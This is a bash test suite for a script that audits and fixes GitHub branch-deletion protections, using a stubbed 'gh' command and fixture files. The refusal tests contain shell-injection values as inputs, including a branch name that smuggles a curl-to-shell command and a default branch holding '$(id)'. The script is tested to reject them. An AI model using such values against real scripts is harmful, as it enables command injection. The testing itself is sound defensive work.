#!/usr/bin/env bash
# Contract tests for scripts/forge-adapt-branch-safety.sh (#620). A stub gh answers from $FIX and
# logs every argument vector; the script sources the real forge-lib.
set -u
HERE="$(CDPATH= cd -- "$(dirname "$0")" && pwd)"
SRC="$HERE/forge-adapt-branch-safety.sh"
pass=0 fail=0
ok() { echo "  ok: $1"; pass=$((pass + 1)); }
bad() { echo "  FAIL: $1"; fail=$((fail + 1)); }
expect() { if [ "$2" = "$3" ]; then ok "$1"; else bad "$1 (expected '$2', got '$3')"; fi; }
contains() { if grep -qF -- "$1" <<< "$2"; then ok "$3"; else bad "$3 (no '$1' in: $2)"; fi; }
lacks() { if grep -qF -- "$1" <<< "$2"; then bad "$3 ('$1' present)"; else ok "$3"; fi; }

T="$(mktemp -d "${TMPDIR:-/tmp}/test-branch-safety.XXXXXX")"
trap 'rm -rf "$T"' EXIT
export FIX="$T/fix"
mkdir -p "$T/bin"
cat > "$T/bin/gh" <<'STUB'
#!/usr/bin/env bash
a="$*"
printf '%s\n' "$a" >> "$FIX/log"
case "$a" in
  "api -X GET repos/"*"/rulesets/"*) f="rs-${a##*/}" ;;
  "api --paginate repos/"*"/rulesets?includes_parents=true") f=list ;;
  "api -X POST repos/"*"/rulesets --input -")
    cat > "$FIX/posted"; f=post
    if [ "$(cat "$FIX/post.rc" 2>/dev/null || echo 0)" = 0 ] && [ ! -e "$FIX/post" ]; then
      jq '. + {id: 99}' "$FIX/posted" > "$FIX/post"
      [ -e "$FIX/noreread" ] || cp "$FIX/post" "$FIX/rs-99"
    fi ;;
  "api -X PATCH repos/"*" --input -")
    cat > "$FIX/patched"; f=patch
    [ "$(cat "$FIX/patch.rc" 2>/dev/null || echo 0)" = 0 ] && jq -s '.[0] + .[1]' "$FIX/repo" "$FIX/patched" > "$FIX/repo.n" && mv "$FIX/repo.n" "$FIX/repo" ;;
  "api -X GET repos/"*) f=repo ;;
  *) exit 1 ;;
esac
[ -e "$FIX/$f" ] && cat "$FIX/$f"
exit "$(cat "$FIX/$f.rc" 2>/dev/null || echo 0)"
STUB
chmod +x "$T/bin/gh"

P="$T/proj"; git init -q "$P"
KIT='forge-kit: never delete long-lived branches'
# fresh <setting: true|false|absent>: a repository whose default branch is main, no rulesets.
fresh() {
  rm -rf "$FIX"; mkdir -p "$FIX"; : > "$FIX/log"; echo '[]' > "$FIX/list"
  case "$1" in
    absent) echo '{"name":"r","default_branch":"main"}' > "$FIX/repo" ;;
    *) echo "{\"name\":\"r\",\"default_branch\":\"main\",\"delete_branch_on_merge\":$1}" > "$FIX/repo" ;;
  esac
  rm -f "$P/.claude/overnight/active.md"
}
# ruleset <id> <name> <include json> [bypass json|-] [enforcement] [rules json] [exclude json]
DEL='[{"type":"deletion"}]'
ruleset() {
  local by="${4:-[]}"
  jq -nc --argjson id "$1" --arg n "$2" --argjson inc "$3" --arg by "$by" --arg en "${5:-active}" \
    --argjson rules "${6:-$DEL}" --argjson ex "${7:-[]}" \
    '{id: $id, name: $n, target: "branch", enforcement: $en, conditions: {ref_name: {include: $inc, exclude: $ex}}, rules: $rules}
     + (if $by == "-" then {} else {bypass_actors: ($by | fromjson)} end)' > "$FIX/rs-$1"
  jq -c --argjson id "$1" --arg n "$2" '. + [{id: $id, name: $n, target: "branch"}]' "$FIX/list" > "$FIX/list.n" && mv "$FIX/list.n" "$FIX/list"
}
run() { out=$(CDPATH= cd -- "$P" && env -u CLAUDE_PROJECT_DIR PATH="$T/bin:$PATH" FORGE_HOST=github FORGE_REPO=o/r "$@" bash "$SRC" 2>"$T/err"); rc=$?; err=$(cat "$T/err"); }
runa() { out=$(CDPATH= cd -- "$P" && env -u CLAUDE_PROJECT_DIR PATH="$T/bin:$PATH" FORGE_HOST=github FORGE_REPO=o/r bash "$SRC" "$@" 2>"$T/err"); rc=$?; err=$(cat "$T/err"); }
writes() { grep -Ec -- '-X (POST|PUT|PATCH|DELETE)' "$FIX/log"; }
TAB=$'\t'

echo "the script itself"
if bash -n "$SRC"; then ok "it parses"; else bad "it parses"; fi
if grep -qw eval "$SRC"; then bad "it evaluates text"; else ok "it has no eval"; fi

echo "report"
fresh false
runa --branch develop
expect "setting off, no rulesets: exit 0" 0 "$rc"
expect "the first row names the repository" "repo${TAB}o/r" "$(head -1 <<< "$out")"
contains "setting${TAB}off" "$out" "it prints setting off"
contains "branch${TAB}main${TAB}unsafe${TAB}no deletion rule" "$out" "main is unsafe with no deletion rule"
contains "branch${TAB}develop${TAB}unsafe${TAB}no deletion rule" "$out" "develop is unsafe with no deletion rule"
contains "advice${TAB}" "$out" "it prints advice"
contains "--apply --branch develop" "$out" "the advice holds the exact --apply command"
lacks "--project" "$out" "the advice never carries --project"
lacks "finding" "$out" "setting off prints no finding"
expect "a report makes no write" 0 "$(writes)"

fresh true; ruleset 7 "release" '["~DEFAULT_BRANCH","refs/heads/develop"]' '[{"actor_type":"RepositoryRole","actor_id":5,"bypass_mode":"always"}]'
runa --branch develop
contains "branch${TAB}develop${TAB}unsafe${TAB}RepositoryRole 5 (always)" "$out" "an admin bypass makes develop unsafe, the actor named"
contains "finding${TAB}unsafe-auto-delete${TAB}main,develop" "$out" "setting on and uncovered branches print the finding"
lacks "advice" "$out" "setting on prints no advice"

fresh true; ruleset 7 "release" '["refs/heads/rel*"]' '[{"actor_type":"Integration","actor_id":3,"bypass_mode":"pull_request"}]'
runa --branch release/1
contains "branch${TAB}release/1${TAB}unsafe${TAB}Integration 3 (pull_request)" "$out" "a glob include matches, and pull_request mode is still unsafe"
contains "branch${TAB}main${TAB}unsafe${TAB}no deletion rule" "$out" "a glob that does not match leaves main with no deletion rule"

fresh true; ruleset 8 "$KIT" '["~DEFAULT_BRANCH","refs/heads/develop"]'
runa --branch develop
contains "branch${TAB}main${TAB}covered" "$out" "an intact kit ruleset covers the default branch"
contains "branch${TAB}develop${TAB}covered" "$out" "and develop"
lacks "finding" "$out" "everything covered prints no finding"
lacks "weakened" "$out" "and no weakened row"

fresh true; ruleset 8 "$KIT" '["~ALL"]'
runa --branch develop
contains "branch${TAB}develop${TAB}covered" "$out" "~ALL covers every branch"

fresh false; ruleset 8 "$KIT" '["~DEFAULT_BRANCH"]'
runa --branch develop --apply
contains "branch${TAB}develop${TAB}unsafe${TAB}not in the kit ruleset include" "$out" "the kit ruleset missing a branch reports it"
lacks "weakened" "$out" "a missing branch is not a weakened row"
expect "and --apply writes nothing" 0 "$(writes)"
contains "refused${TAB}" "$out" "and says why"

for w in "bypass list is not empty|[{\"actor_type\":\"RepositoryRole\",\"actor_id\":5,\"bypass_mode\":\"always\"}]|active|[{\"type\":\"deletion\"}]|[]" \
         "enforcement is not active|[]|evaluate|[{\"type\":\"deletion\"}]|[]" \
         "no deletion rule|[]|active|[{\"type\":\"non_fast_forward\"}]|[]" \
         "exclude is not empty|[]|active|[{\"type\":\"deletion\"}]|[\"refs/heads/x\"]"; do
  IFS='|' read -r cond by en rules ex <<< "$w"
  fresh false; ruleset 8 "$KIT" '["~ALL"]' "$by" "$en" "$rules" "$ex"
  runa --apply
  contains "weakened${TAB}8${TAB}$cond" "$out" "a kit ruleset whose $cond is weakened"
  expect "and --apply writes nothing ($cond)" 0 "$(writes)"
done

fresh false; ruleset 8 "$KIT" '["~ALL"]'; ruleset 9 "$KIT" '["~ALL"]'
runa --apply
contains "weakened${TAB}8,9${TAB}duplicate name" "$out" "two kit rulesets are a duplicate name"
expect "and --apply writes nothing (duplicate)" 0 "$(writes)"

fresh true; ruleset 8 "$KIT" '["~ALL"]' -
runa
contains "branch${TAB}main${TAB}cannot-verify${TAB}the kit ruleset bypass list is not visible" "$out" "a hidden kit bypass list is cannot-verify"
contains "finding${TAB}unsafe-auto-delete${TAB}main" "$out" "and with the setting on it is a finding"

fresh true; ruleset 7 "release" '["refs/heads/develop"]' -
runa --branch develop
contains "branch${TAB}develop${TAB}cannot-verify${TAB}a deletion ruleset that may target it hides its bypass list" "$out" "another deletion ruleset hiding its bypass list is cannot-verify"
contains "branch${TAB}main${TAB}unsafe${TAB}no deletion rule" "$out" "a ruleset that cannot target main does not make it cannot-verify"

fresh absent; runa --branch develop
contains "setting${TAB}unknown${TAB}hidden from this caller" "$out" "a hidden setting field is unknown"
contains "finding${TAB}auto-delete-unverifiable${TAB}main,develop" "$out" "and prints auto-delete-unverifiable"
lacks "advice" "$out" "and no advice row"
lacks "setting${TAB}off" "$out" "and never setting off"

fresh true; ruleset 7 "release" '["refs/heads/v*.x"]' '[{"actor_type":"RepositoryRole","actor_id":5,"bypass_mode":"always"}]'
runa --branch v2.x
contains "branch${TAB}v2.x${TAB}unsafe${TAB}RepositoryRole 5 (always)" "$out" "a dotted glob include matches a dotted branch"
fresh true; ruleset 7 "release" '["refs/heads/release-1.*"]' -
runa --branch release-1.2
contains "branch${TAB}release-1.2${TAB}cannot-verify" "$out" "a dotted glob with a hidden bypass list is cannot-verify"
fresh true; ruleset 7 "release" '["refs/heads/v1.x"]' '[{"actor_type":"RepositoryRole","actor_id":5,"bypass_mode":"always"}]'
runa --branch v1yx
contains "branch${TAB}v1yx${TAB}unsafe${TAB}no deletion rule" "$out" "a dot in a pattern is literal"
for by in '[{"actor_type":"RepositoryRole","actor_id":5,"bypass_mode":"always"}]' -; do
  fresh true; ruleset 7 "release" '["refs/heads/develop"]' "$by"; ruleset 8 "$KIT" '["~DEFAULT_BRANCH","refs/heads/develop"]'
  runa --branch develop
  contains "branch${TAB}develop${TAB}covered" "$out" "the kit ruleset layered over a bypassed one covers (bypass ${by:0:1})"
done

echo "read failures"
fresh false; echo '[{"message":"Not Found"}]' > "$FIX/list"; echo 1 > "$FIX/list.rc"
runa --apply
contains "rulesets${TAB}unreadable" "$out" "a failed paginate is unreadable, not an empty list"
contains "branch${TAB}main${TAB}cannot-verify${TAB}rulesets unreadable" "$out" "and every branch is cannot-verify"
expect "and --apply writes nothing (failed list)" 0 "$(writes)"
expect "exit 0 (failed list)" 0 "$rc"

fresh false; ruleset 7 "release" '["~ALL"]'; echo '{"message":"Not Found"}' > "$FIX/rs-7"; echo 1 > "$FIX/rs-7.rc"
runa
contains "branch${TAB}main${TAB}cannot-verify" "$out" "a failed single ruleset read is cannot-verify"

fresh false; echo '[{"id":"7x","name":"odd","target":"branch"}]' > "$FIX/list"
runa
contains "rulesets${TAB}unreadable" "$out" "a non-numeric ruleset id is skipped with an unreadable row"
lacks "rulesets/7x" "$(cat "$FIX/log")" "and never reaches a request path"

fresh false; echo '{"message":"Not Found"}' > "$FIX/repo"; echo 1 > "$FIX/repo.rc"
runa --apply
contains "branch${TAB}(default)${TAB}cannot-verify${TAB}repository unreadable" "$out" "a failed repository read is cannot-verify"
lacks "branch${TAB}null" "$out" "and the error object's null is never a branch"
expect "and --apply writes nothing (failed repository)" 0 "$(writes)"

fresh false; echo '{"name":"r","default_branch":"m$(id)","delete_branch_on_merge":false}' > "$FIX/repo"
runa --apply
contains "branch${TAB}(default)${TAB}cannot-verify${TAB}repository unreadable" "$out" "a shell-hostile default branch name is cannot-verify"
lacks '$(id)' "$out" "and the name is never printed"
expect "and --apply writes nothing (hostile default name)" 0 "$(writes)"

echo "--apply"
fresh false
runa --branch develop --apply
expect "apply on a clean repository exits 0" 0 "$rc"
expect "it posts the exact kit ruleset" \
  "{\"name\":\"$KIT\",\"target\":\"branch\",\"enforcement\":\"active\",\"bypass_actors\":[],\"conditions\":{\"ref_name\":{\"include\":[\"~DEFAULT_BRANCH\",\"refs/heads/develop\"],\"exclude\":[]}},\"rules\":[{\"type\":\"deletion\"}]}" \
  "$(cat "$FIX/posted" 2>/dev/null)"
contains "applied${TAB}ruleset${TAB}99" "$out" "and reports the ruleset id"
grep -q '^api -X GET repos/o/r/rulesets/99$' "$FIX/log" && ok "it re-reads the kit ruleset by id" || bad "it re-reads the kit ruleset by id"
[ "$(grep -n 'rulesets/99$' "$FIX/log" | cut -d: -f1)" -lt "$(grep -n 'PATCH' "$FIX/log" | cut -d: -f1)" ] 2>/dev/null \
  && ok "the re-read comes before the PATCH" || bad "the re-read comes before the PATCH"
expect "it patches delete_branch_on_merge true" '{"delete_branch_on_merge":true}' "$(cat "$FIX/patched" 2>/dev/null)"
contains "applied${TAB}setting${TAB}true" "$out" "and confirms it by reading back"
: > "$FIX/log"; jq -c '[{id: 99, name: .name, target: "branch"}]' "$FIX/rs-99" > "$FIX/list"
runa --branch develop --apply
expect "a second --apply on the fixed repository sends no POST and no PATCH" 0 "$(writes)"
lacks "applied" "$out" "and applies nothing"

fresh false; echo '{"message":"Forbidden"}' > "$FIX/post"; echo 1 > "$FIX/post.rc"
runa --apply
contains "refused${TAB}admin rights are needed" "$out" "a rejected POST is refused, report only"
expect "and no PATCH follows" 0 "$(grep -c PATCH "$FIX/log")"
expect "exit 0 (rejected POST)" 0 "$rc"

fresh false; echo '{"message":"Forbidden"}' > "$FIX/patch"; echo 1 > "$FIX/patch.rc"
runa --apply
contains "refused${TAB}admin rights are needed" "$out" "a rejected PATCH is refused, report only"
lacks "applied${TAB}setting" "$out" "and the setting is not reported applied"

fresh false; : > "$FIX/noreread"; echo 1 > "$FIX/rs-99.rc"
runa --apply
contains "applied${TAB}ruleset${TAB}99" "$out" "the ruleset is created before the failed re-read"
contains "refused${TAB}the kit ruleset could not be confirmed on re-read" "$out" "a failed re-read counts as not covered"
expect "and no PATCH follows a failed re-read" 0 "$(grep -c PATCH "$FIX/log")"

echo "refusals"
fresh false; runa --branch 'rel;curl${IFS}h|sh'
expect "a shell-hostile branch name exits 2" 2 "$rc"
expect "before any request" "" "$(cat "$FIX/log")"
fresh false; runa --branch 'a b'
expect "a branch name with a space exits 2" 2 "$rc"
fresh false; runa --bogus; expect "an unknown option exits 2" 2 "$rc"
fresh false; run FORGE_DRY_RUN=1
expect "a dry run exits 4" 4 "$rc"; expect "and sends nothing" "" "$(cat "$FIX/log")"
contains "refused${TAB}FORGE_DRY_RUN=1" "$out" "and says why"
fresh false; mkdir -p "$P/.claude/overnight"; : > "$P/.claude/overnight/active.md"
runa --apply
expect "--apply under an armed overnight run exits 4" 4 "$rc"; expect "and sends nothing (git root)" "" "$(cat "$FIX/log")"
runa
expect "a report under an armed overnight run still runs" 0 "$rc"
rm -f "$P/.claude/overnight/active.md"
C="$T/cpd"; mkdir -p "$C/.claude/overnight"; : > "$C/.claude/overnight/active.md"
fresh false
out=$(CDPATH= cd -- "$P" && PATH="$T/bin:$PATH" FORGE_HOST=github FORGE_REPO=o/r CLAUDE_PROJECT_DIR="$C" bash "$SRC" --apply 2>/dev/null); rc=$?
expect "an overnight run seen only through CLAUDE_PROJECT_DIR exits 4" 4 "$rc"
expect "and sends nothing (CLAUDE_PROJECT_DIR)" "" "$(cat "$FIX/log")"
fresh false; git -C "$P" commit -q --allow-empty -m init -c user.name=t -c user.email=t@example.invalid 2>/dev/null \
  || git -C "$P" -c user.name=t -c user.email=t@example.invalid commit -q --allow-empty -m init
git -C "$P" worktree add -q "$T/wt" 2>/dev/null
mkdir -p "$P/.claude/overnight"; : > "$P/.claude/overnight/active.md"
out=$(CDPATH= cd -- "$T/wt" && env -u CLAUDE_PROJECT_DIR PATH="$T/bin:$PATH" FORGE_HOST=github FORGE_REPO=o/r bash "$SRC" --apply 2>/dev/null); rc=$?
expect "an overnight run seen from a linked worktree exits 4" 4 "$rc"
expect "and sends nothing (linked worktree)" "" "$(cat "$FIX/log")"
rm -f "$P/.claude/overnight/active.md"
fresh false; out=$(CDPATH= cd -- "$P" && PATH="$T/bin:$PATH" FORGE_HOST=forgejo FORGE_API_URL=https://forge.example.com FORGE_REPO=o/r bash "$SRC" --apply 2>/dev/null); rc=$?
expect "Forgejo is unsupported, exit 0" "unsupported${TAB}forgejo${TAB}see #622/0" "$out/$rc"
expect "and sends nothing (Forgejo)" "" "$(cat "$FIX/log")"
fresh false; runa --project "$T/nowhere"; expect "a --project that does not exist exits 2" 2 "$rc"
mkdir -p "$T/plain"; out=$(CDPATH= cd -- "$P" && GIT_CEILING_DIRECTORIES="$T" PATH="$T/bin:$PATH" FORGE_HOST=github FORGE_REPO=o/r bash "$SRC" --project "$T/plain" 2>/dev/null); rc=$?; expect "a --project outside a git work tree exits 2" 2 "$rc"

echo "--project binds the repository"
A="$T/A"; B="$T/B"; git init -q "$A"; git init -q "$B"
git -C "$A" remote add origin https://github.com/a/A.git; git -C "$B" remote add origin https://github.com/b/B.git
fresh false
out=$(CDPATH= cd -- "$B" && env -u CLAUDE_PROJECT_DIR -u FORGE_HOST -u FORGE_REPO -u FORGE_API_URL -u FORGE_REMOTE PATH="$T/bin:$PATH" bash "$SRC" --project "$A" --apply 2>"$T/err"); rc=$?
expect "the repo row names --project's repository" "repo${TAB}a/A" "$(head -1 <<< "$out")"
lacks "b/B" "$(cat "$FIX/log")" "and no request names the cwd's repository"
contains "repos/a/A/rulesets" "$(cat "$FIX/log")" "and the writes go to --project's repository"

echo ""
echo "forge-adapt-branch-safety tests: $pass passed, $fail failed"
[ "$fail" -eq 0 ]
